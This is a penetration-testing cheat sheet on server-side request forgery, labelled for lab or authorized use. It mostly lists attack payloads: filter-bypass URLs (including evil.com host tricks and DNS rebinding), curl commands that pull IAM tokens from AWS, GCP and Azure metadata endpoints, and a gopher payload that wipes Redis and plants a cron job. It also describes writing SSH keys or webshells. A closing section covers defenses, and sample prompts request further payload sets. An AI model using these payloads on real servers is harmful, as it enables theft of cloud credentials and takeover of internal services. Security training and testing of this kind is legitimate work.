# 24 - SSRF Cheatsheet (lab / authorized)

SSRF = the server sends requests on your behalf. Goal: prove the server can reach internal hosts / cloud metadata, then escalate from read to write (Redis, Docker socket, K8s, cloud credentials).

## 1. Indicators and injection points

- URL/path/host params: `url=`, `uri=`, `next=`, `dest=`, `redirect=`, `image=`, `feed=`, `webhook=`, `callback=`, `proxy=`, `fetch=`, `link=`, `src=`.
- Features: import image/file from URL, webhook test, PDF/HTML render, avatar fetch, RSS reader, URL preview, SSO metadata/JWKS fetch, open-graph scraper.
- Headers that may be used: `Host`, `X-Forwarded-Host`, `X-Forwarded-For`, `Referer`, `Origin`, `X-Original-URL`.
- Try immediately: `http://127.0.0.1:80`, `http://localhost`, `http://[::1]`, `http://169.254.169.254/latest/meta-data/`. Distinguish "connection refused" (reachable but port closed) from "invalid url"/timeout (filtered).

## 2. IP / filter bypass

| Filter | Test payloads |
|---|---|
| Blocks `127.0.0.1` as a string | `http://127.1/`, `http://2130706433/`, `http://0x7f000001/`, `http://017700000001/`, `http://[::ffff:127.0.0.1]/`, `http://0/` |
| Blocks `localhost` | `http://localtest.me/`, `http://127.0.0.1.nip.io/`, `http://spoofed.burpcollaborator.net` (DNS rebinding) |
| Only allows http(s) | try `gopher://`, `dict://`, `file://`, `ftp://`, `ldap://`, `jar:`, `netdoc:`; if normalized, smuggle `http://x@127.0.0.1/` |
| Path-based block | `http://127.0.0.1:6379/%0d%0a`, `http://127.0.0.1:80/#@evil.com`, `http://evil.com@127.0.0.1/` |
| Blocks redirects | stand up your own server returning `302 Location: http://169.254.169.254/...`; try 301/302/303/307/308 across hops |
| http(s)-only SSRF + host allowlist | DNS rebinding: domain returns A `1.2.3.4` on the 1st lookup, `127.0.0.1` on the 2nd, TTL 0 |

## 3. Cloud metadata

```bash
# AWS IMDSv1
curl -s http://169.254.169.254/latest/meta-data/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
# AWS IMDSv2 (cần PUT lấy token; SSRF thường khó hơn nhưng thử)
curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
curl -s http://169.254.169.254/latest/meta-data/ -H 'X-aws-ec2-metadata-token: <TOKEN>'
# GCP (cần header Metadata-Flavor: Google)
curl -s http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token -H 'Metadata-Flavor: Google'
# Azure
curl -s 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -H 'Metadata: true'
# DigitalOcean / Alibaba / Oracle (lab)
curl -s http://169.254.169.254/metadata/v1/ ; curl -s http://100.100.100.200/latest/meta-data/
```

- Required headers like `Metadata-Flavor` / `Metadata: true`: find a header injection point (`X-Forwarded-*`, proxy endpoints) or protocol smuggling.
- ECS task metadata: `http://169.254.170.2/v2/credentials/<id>`; EKS Pod Identity: `http://169.254.170.23/v1/credentials`.

## 4. Non-HTTP protocols

```text
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$30%0d%0a<CRON_PAYLOAD>%0d%0a
dict://127.0.0.1:6379/info
file:///etc/passwd
http://127.0.0.1:2375/containers/json        # Docker daemon
http://127.0.0.1:10255/pods                  # kubelet read-only
http://127.0.0.1:8500/v1/catalog/services    # Consul
http://127.0.0.1:9000/                      # MinIO / internal admin
```

- Redis via gopher: write cron `/var/spool/cron/crontabs/root`, SSH `authorized_keys`, webshell into webroot. On Redis 6+ ACL, send `AUTH` first.
- Overwriting DNS or internal config: only in an authorized lab; always clean up after testing.

## 5. Blind SSRF

- Use OAST: `interactsh-client`, Burp Collaborator, webhook.site — paste the domain into the parameter, wait for DNS/HTTP callbacks, read the User-Agent to learn which client library sent it.
- Distinguish DNS-only vs HTTP: change the scheme `http`, `https`, `ftp`; inspect the port in the callback.
- If only DNS leaks out: try redirecting to an internal IP in Location, or DNS rebinding.
- Response timing is a blind channel: `127.0.0.1:22` open → fast; closed port → fast error; filtered → timeout.

## 6. Tools and labs

```bash
# lab local
docker run -d -p 6379:6379 redis:7
python3 -m http.server 8000
# OAST
interactsh-client -v
# quét
nuclei -u https://target.example -tags ssrf -rate-limit 10
# kiểm tra redirect / gopher
curl -v 'https://target.example/fetch?url=http://127.1:6379/'
```

- Legit labs: PortSwigger Web Security Academy SSRF, TryHackMe SSRF, HackTheBox (SSRF boxes), `vulhub` ssrf cases.

## 7. Defenses

- Allowlist scheme + host after DNS resolution; block private/link-local/loopback IPs after the final resolve (defeat DNS rebinding by resolving once and pinning the IP).
- Disable auto-redirects or re-validate every hop; restrict ports to an allowlist (80/443).
- Cloud: enforce IMDSv2 (`HttpTokens=required`), hop limit = 1; don't attach overly broad roles to EC2/ECS tasks.
- Separate network egress for the fetch service; metadata endpoint only for workloads that need it.
- Log user-supplied URLs, alert when DNS resolves to `127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254/16`, `::1`, `fc00::/7`.

## 8. Sample prompts

- "Endpoint `/api/import?url=` calls `requests.get(url)` with a 5s timeout. Write a prioritized 12-payload SSRF test set: localhost, AWS/GCP/Azure metadata, IP encoding bypasses, gopher to Redis. Include how to confirm from the response."
- "Only blind SSRF (DNS callback). Write a process to distinguish DNS-only from HTTP, how to try internal redirects and DNS rebinding, with interactsh-client commands."
- "Review Node.js code that fetches a user-supplied URL. List 6 typical SSRF bugs and the minimal patch for each."
